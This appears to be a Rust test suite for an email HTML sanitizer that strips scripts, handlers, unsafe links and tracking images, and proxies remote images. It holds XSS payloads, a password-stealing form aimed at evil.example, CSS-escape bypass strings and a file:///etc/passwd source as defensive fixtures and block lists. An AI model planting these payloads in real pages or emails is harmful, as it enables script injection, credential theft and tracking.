use std::sync::{Arc, Mutex};

use gyre_crypto::mac::MacKey;
use user_id::UserId;
use uuid::Uuid;

use super::*;
use crate::{images::ImageLinks, models::EmailId};

/// Clean `untrusted`, removing every remote image.
fn without_images(untrusted: &str) -> SafeHtml {
    SafeHtml::sanitize(untrusted, |_| None)
}

/// Stands in for the service: signs references for one reader's email.
#[derive(Clone)]
struct Proxy {
    links: ImageLinks,
    owner: UserId,
    email: EmailId,
}

impl Proxy {
    fn new() -> Self {
        Self {
            links: ImageLinks::new(MacKey::random().expect("a random key")),
            owner: UserId(Uuid::now_v7()),
            email: EmailId(Uuid::now_v7()),
        }
    }

    fn reference(&self, url: &ImageUrl) -> ImageReference {
        self.links.reference(self.owner, self.email, url)
    }

    /// Clean `untrusted`, pointing every remote image at this proxy.
    fn clean(&self, untrusted: &str) -> SafeHtml {
        let proxy = self.clone();

        SafeHtml::sanitize(untrusted, move |url| Some(proxy.reference(url)))
    }

    /// `reference` as it appears inside an attribute, where `&` is escaped.
    fn in_markup(&self, url: &str) -> String {
        let url = ImageUrl::parse(url).expect("an image address");

        self.reference(&url).as_str().replace('&', "&amp;")
    }
}

/// Clean `untrusted`, pointing every remote image at a proxy.
fn through_proxy(untrusted: &str) -> SafeHtml {
    Proxy::new().clean(untrusted)
}

/// Everything that can run code or send data somewhere, in one message.
const HOSTILE: &str = r#"
    <script>alert(1)</script>
    <p onclick="alert(2)" onmouseover="alert(3)">Hello</p>
    <a href="javascript:alert(4)">click</a>
    <a href="JaVaScRiPt:alert(5)">click</a>
    <a href="data:text/html,<script>alert(6)</script>">click</a>
    <img src="x" onerror="alert(7)">
    <iframe src="https://evil.example/"></iframe>
    <object data="https://evil.example/x.swf"></object>
    <embed src="https://evil.example/x.swf">
    <form action="https://evil.example/steal"><input name="password"><button>Sign in</button></form>
    <style>body { background: url(https://evil.example/track.gif) }</style>
    <link rel="stylesheet" href="https://evil.example/x.css">
    <meta http-equiv="refresh" content="0;url=https://evil.example/">
    <base href="https://evil.example/">
    <svg onload="alert(8)"><script>alert(9)</script></svg>
    <math><mtext><script>alert(10)</script></mtext></math>
    <div style="width: expression(alert(11))">x</div>
    <div style="background: url(javascript:alert(12))">y</div>
    <div style="behavior: url(evil.htc)">z</div>
"#;

#[test]
fn nothing_that_runs_code_or_submits_data_survives() {
    for (policy, cleaned) in [
        ("without images", without_images(HOSTILE)),
        ("through the proxy", through_proxy(HOSTILE)),
    ] {
        let html = cleaned.as_str().to_ascii_lowercase();

        for forbidden in [
            "<script",
            "alert(",
            "onclick",
            "onmouseover",
            "onerror",
            "onload",
            "javascript:",
            "data:text",
            "<iframe",
            "<object",
            "<embed",
            "<form",
            "<input",
            "<button",
            "<style",
            "<link",
            "<meta",
            "<base",
            "<svg",
            "<math",
            "expression(",
            "behavior:",
            "evil.example",
        ] {
            assert!(
                !html.contains(forbidden),
                "{forbidden:?} survived {policy}: {html}"
            );
        }

        // The harmless text around it is still there.
        assert!(html.contains("hello"));
    }
}

#[test]
fn the_page_title_is_not_shown_as_text() {
    let html = without_images(
        "<html><head><title>Domino's</title></head><body><p>Order now</p></body></html>",
    );

    assert!(!html.as_str().contains("Domino"), "{}", html.as_str());
    assert!(html.as_str().contains("Order now"));
}

#[test]
fn ordinary_email_formatting_is_kept() {
    let html = without_images(
        r##"
        <table width="600" cellpadding="0" cellspacing="0" bgcolor="#ffffff" align="center">
          <tr><td style="font-size: 16px; color: #333333; padding: 20px" valign="top">
            <h1>Your order</h1>
            <p>Thanks, <b>Ada</b>. It <em>shipped</em> today.</p>
            <ul><li>One <font color="red" size="2">red</font> thing</li></ul>
            <blockquote>Earlier message</blockquote>
          </td></tr>
        </table>
        "##,
    );
    let html = html.as_str();

    for kept in [
        r#"width="600""#,
        r#"cellpadding="0""#,
        r##"bgcolor="#ffffff""##,
        r#"align="center""#,
        r#"style="font-size: 16px; color: #333333; padding: 20px""#,
        r#"valign="top""#,
        "<h1>Your order</h1>",
        "<b>Ada</b>",
        "<em>shipped</em>",
        "<li>",
        r#"<font color="red" size="2">"#,
        "<blockquote>",
    ] {
        assert!(html.contains(kept), "{kept:?} was removed from: {html}");
    }
}

#[test]
fn links_open_in_a_new_tab_without_a_referrer_or_an_opener() {
    let html = without_images(r#"<a href="https://example.com/offer?id=1">Offer</a>"#);

    assert_eq!(
        html.as_str(),
        r#"<a href="https://example.com/offer?id=1" target="_blank" rel="noopener noreferrer">Offer</a>"#
    );
}

#[test]
fn a_link_cannot_override_how_it_opens() {
    let html = without_images(r#"<a href="https://example.com/" target="_top" rel="opener">x</a>"#);

    assert!(html.as_str().contains(r#"target="_blank""#));
    assert!(!html.as_str().contains("_top"));
    assert!(html.as_str().contains(r#"rel="noopener noreferrer""#));
    assert!(!html.as_str().contains(r#"rel="opener""#));
}

#[test]
fn mail_links_are_kept_and_other_schemes_lose_their_address() {
    let html = without_images(
        r#"<a href="mailto:ada@example.com">mail</a>
           <a href="ftp://example.com/file">ftp</a>
           <a href="/relative/path">relative</a>"#,
    );
    let html = html.as_str();

    assert!(html.contains(r#"href="mailto:ada@example.com""#));
    assert!(!html.contains("ftp://"));
    assert!(!html.contains("/relative/path"));
    // The link text stays readable.
    assert!(html.contains(">ftp</a>"));
}

#[test]
fn no_image_is_left_pointing_at_the_senders_server() {
    let untrusted = r#"<p>Hi</p><img src="https://tracker.example/open.gif?u=42" width="1" height="1" alt="">
           <img src="http://cdn.example/logo.png" alt="Logo">
           <img src="//cdn.example/protocol-relative.png" alt="Banner">
           <img src="HTTPS://CDN.EXAMPLE/SHOUTING.PNG" alt="Loud">"#;

    for cleaned in [without_images(untrusted), through_proxy(untrusted)] {
        let html = cleaned.as_str().to_ascii_lowercase();

        assert!(!html.contains("tracker.example"), "{html}");
        assert!(!html.contains("cdn.example"), "{html}");
        // What the image was is still said.
        assert!(html.contains(r#"alt="logo""#));
    }
}

#[test]
fn a_remote_image_loads_through_the_reference_the_caller_gives() {
    let proxy = Proxy::new();

    let cleaned = proxy.clean(r#"<img src="https://cdn.example/logo.png" alt="Logo" width="120">"#);

    assert_eq!(
        cleaned.as_str(),
        format!(
            r#"<img src="{}" alt="Logo" width="120">"#,
            proxy.in_markup("https://cdn.example/logo.png")
        )
    );
}

#[test]
fn an_address_without_a_scheme_is_a_remote_image_too() {
    let proxy = Proxy::new();

    let cleaned = proxy.clean(r#"<img src="//cdn.example/banner.png">"#);

    assert_eq!(
        cleaned.as_str(),
        format!(
            r#"<img src="{}">"#,
            proxy.in_markup("https://cdn.example/banner.png")
        )
    );
}

#[test]
fn the_caller_is_asked_about_the_address_exactly_as_the_email_wrote_it() -> anyhow::Result<()> {
    let asked = Arc::new(Mutex::new(Vec::new()));
    let record = Arc::clone(&asked);

    SafeHtml::sanitize(
        r#"<img src="https://cdn.example/a.png?x=1&amp;y=2"><img src=" http://cdn.example/b.gif ">"#,
        move |url| {
            if let Ok(mut asked) = record.lock() {
                asked.push(url.as_str().to_owned());
            }
            None
        },
    );

    let asked = asked
        .lock()
        .map_err(|_| anyhow::anyhow!("the record was poisoned"))?;
    assert_eq!(
        *asked,
        [
            "https://cdn.example/a.png?x=1&y=2",
            "http://cdn.example/b.gif"
        ]
    );
    Ok(())
}

#[test]
fn an_image_the_caller_declines_is_removed() {
    let proxy = Proxy::new();
    let signer = proxy.clone();

    let cleaned = SafeHtml::sanitize(
        r#"<img src="https://cdn.example/keep.png" alt="Keep"><img src="https://cdn.example/drop.png" alt="Drop">"#,
        move |url| {
            url.as_str()
                .ends_with("keep.png")
                .then(|| signer.reference(url))
        },
    );

    assert_eq!(
        cleaned.as_str(),
        format!(
            r#"<img src="{}" alt="Keep"><img alt="Drop">"#,
            proxy.in_markup("https://cdn.example/keep.png")
        )
    );
}

#[test]
fn only_so_many_remote_images_are_kept_in_one_email() {
    let untrusted: String = (0..MAX_IMAGES_PER_EMAIL + 25)
        .map(|n| format!(r#"<img src="https://cdn.example/{n}.png">"#))
        .collect();

    let cleaned = through_proxy(&untrusted);

    assert_eq!(
        cleaned.as_str().matches("image?u=").count(),
        MAX_IMAGES_PER_EMAIL
    );
    assert!(!cleaned.as_str().contains("cdn.example"));
}

#[test]
fn images_inside_the_message_always_show_and_are_not_sent_to_the_caller() {
    let embedded = r#"<img src="data:image/png;base64,iVBORw0KGgo=" alt="Chart">"#;

    for cleaned in [without_images(embedded), through_proxy(embedded)] {
        assert!(
            cleaned
                .as_str()
                .contains("data:image/png;base64,iVBORw0KGgo=")
        );
        assert!(!cleaned.as_str().contains("image?u="));
    }
}

#[test]
fn image_addresses_that_are_neither_remote_nor_embedded_images_are_dropped() {
    let cleaned = through_proxy(
        r#"<img src="cid:logo@example.com" alt="Attached logo">
           <img src="data:text/html;base64,PHNjcmlwdD4=" alt="Not an image">
           <img src="/api/auth/logout" alt="Relative">
           <img src="html" alt="Relative to the document">
           <img src="file:///etc/passwd" alt="File">"#,
    );
    let html = cleaned.as_str();

    assert!(!html.contains("src="), "{html}");
    assert!(html.contains(r#"alt="Attached logo""#));
}

#[test]
fn a_reference_written_by_the_sender_is_removed_wherever_it_is() {
    // What the sender is after: an address of their choosing fetched by
    // Gyre, or a link into the app. A reference in the email is never one
    // this service signed, and none of them may reach the reader.
    let cleaned = through_proxy(
        r#"<img src="image?u=aHR0cDovLzEwLjAuMC4xLw&amp;s=Zm9yZ2Vk" alt="Forged image">
           <a href="image?u=aHR0cDovLzEwLjAuMC4xLw&amp;s=Zm9yZ2Vk">Forged link</a>
           <a href=" image?u=aHR0cDovLzEwLjAuMC4xLw&amp;s=Zm9yZ2Vk">Padded</a>
           <blockquote cite="image?u=aHR0cDovLzEwLjAuMC4xLw&amp;s=Zm9yZ2Vk">Cited</blockquote>
           <a href="/api/auth/logout">Into the app</a>
           <a href="../../notes">Up and over</a>"#,
    );
    let html = cleaned.as_str();

    assert!(!html.contains("image?u="), "{html}");
    assert!(!html.contains("href="), "{html}");
    assert!(!html.contains("cite="), "{html}");
    assert!(!html.contains("src="), "{html}");
    // The text around them stays readable.
    assert!(html.contains(">Forged link</a>"));
}

#[test]
fn a_style_keeps_its_layout_and_loses_what_loads_an_image() {
    let cleaned = through_proxy(
        r#"<table><tr><td style="color: red; background: url(https://tracker.example/bg.png) no-repeat; padding: 8px">x</td></tr></table>"#,
    );
    let html = cleaned.as_str();

    assert!(!html.contains("tracker.example"), "{html}");
    assert!(!html.contains("url("), "{html}");
    assert!(html.contains("color: red"), "{html}");
    assert!(html.contains("padding: 8px"), "{html}");
}

#[test]
fn no_way_of_loading_an_image_from_a_style_survives() {
    for style in [
        "background: url(https://tracker.example/a.png)",
        "background: URL( 'https://tracker.example/a.png' )",
        "background-image: image-set('https://tracker.example/a.png' 1x)",
        "background-image: -webkit-image-set(url(https://tracker.example/a.png) 1x)",
        "background-image: image('https://tracker.example/a.png')",
        "list-style-image: url(//tracker.example/a.png)",
        "content: url(https://tracker.example/a.png)",
        "cursor: url(https://tracker.example/a.cur), auto",
        // CSS escapes that spell `url` without containing it.
        r"background: u\72l(https://tracker.example/a.png)",
        r"background: \75rl(https://tracker.example/a.png)",
        // A quoted `;` must not let half a declaration through as a new one.
        "background: url('https://tracker.example/a;b.png'); color: red",
        "color: red; background: url(\"x;background:url(https://tracker.example/a.png)\")",
    ] {
        let cleaned = through_proxy(&format!(r#"<p style="{style}">x</p>"#));
        let html = cleaned.as_str().to_ascii_lowercase();

        assert!(!html.contains("tracker.example"), "{style:?} left: {html}");
        assert!(!html.contains("url("), "{style:?} left: {html}");
        assert!(!html.contains("image-set("), "{style:?} left: {html}");
    }
}

#[test]
fn a_style_that_only_loads_an_image_is_removed_whole() {
    let cleaned =
        through_proxy(r#"<p style="background: url(https://tracker.example/a.png);">x</p>"#);

    assert_eq!(cleaned.as_str(), "<p>x</p>");
}

#[test]
fn text_that_looks_like_markup_stays_text() {
    let cleaned = without_images("<p>Use &lt;script&gt; tags &amp; such: 1 &lt; 2</p>");

    assert_eq!(
        cleaned.as_str(),
        "<p>Use &lt;script&gt; tags &amp; such: 1 &lt; 2</p>"
    );
}
